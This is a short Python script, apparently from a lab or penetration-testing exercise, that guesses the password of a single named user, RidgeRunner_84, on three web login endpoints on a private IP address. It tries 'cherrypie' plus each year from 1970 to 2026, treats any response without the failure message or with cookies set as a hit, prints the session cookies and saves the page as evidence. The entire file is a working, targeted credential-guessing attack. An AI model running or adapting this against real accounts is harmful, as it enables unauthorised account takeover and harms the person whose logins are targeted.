import http.cookiejar
import urllib.request
import urllib.parse
from pathlib import Path

BASE = "http://10.128.153.203:8080"

WORDS = ["cherrypie", "CherryPie", "Cherrypie", "cherry_pie", "cherry"]
YEARS = [str(y) for y in range(1970, 2027)]

# Test cherrypie + all years 1970..2026 on /trekkie/login first (confirmed username RidgeRunner_84),
# and also test on /peakbook/
def check_login(path, ufield, pfield, user, pw):
    cj = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
    data = urllib.parse.urlencode({ufield: user, pfield: pw}).encode()
    req = urllib.request.Request(BASE + path, data=data, method="POST")
    with opener.open(req, timeout=8) as resp:
        body = resp.read().decode("utf-8", "replace")
        return resp.status, resp.geturl(), list(cj), body

for path, ufield, pfield, fail_marker in [
    ("/trekkie/login", "username", "password", "don&#39;t match"),
    ("/peakbook/", "login", "password", "Incorrect email/username or password"),
    ("/towncryer/login", "username", "password", "Invalid username or password"),
]:
    print(f"Testing {path} for RidgeRunner_84 with cherrypie + 1970..2026...")
    found = False
    for y in YEARS:
        pw = "cherrypie" + y
        st, url, cookies, body = check_login(path, ufield, pfield, "RidgeRunner_84", pw)
        if fail_marker not in body or len(cookies) > 0:
            print(f"SUCCESS! {path} pw={pw!r} status={st} url={url} cookies={[(c.name,c.value) for c in cookies]}")
            Path(f"evidence/web/hit_{path.strip('/').replace('/','_')}.html").write_text(body)
            found = True
            break
    if not found:
        print(f"  No hit on {path} for cherrypie+1970..2026")
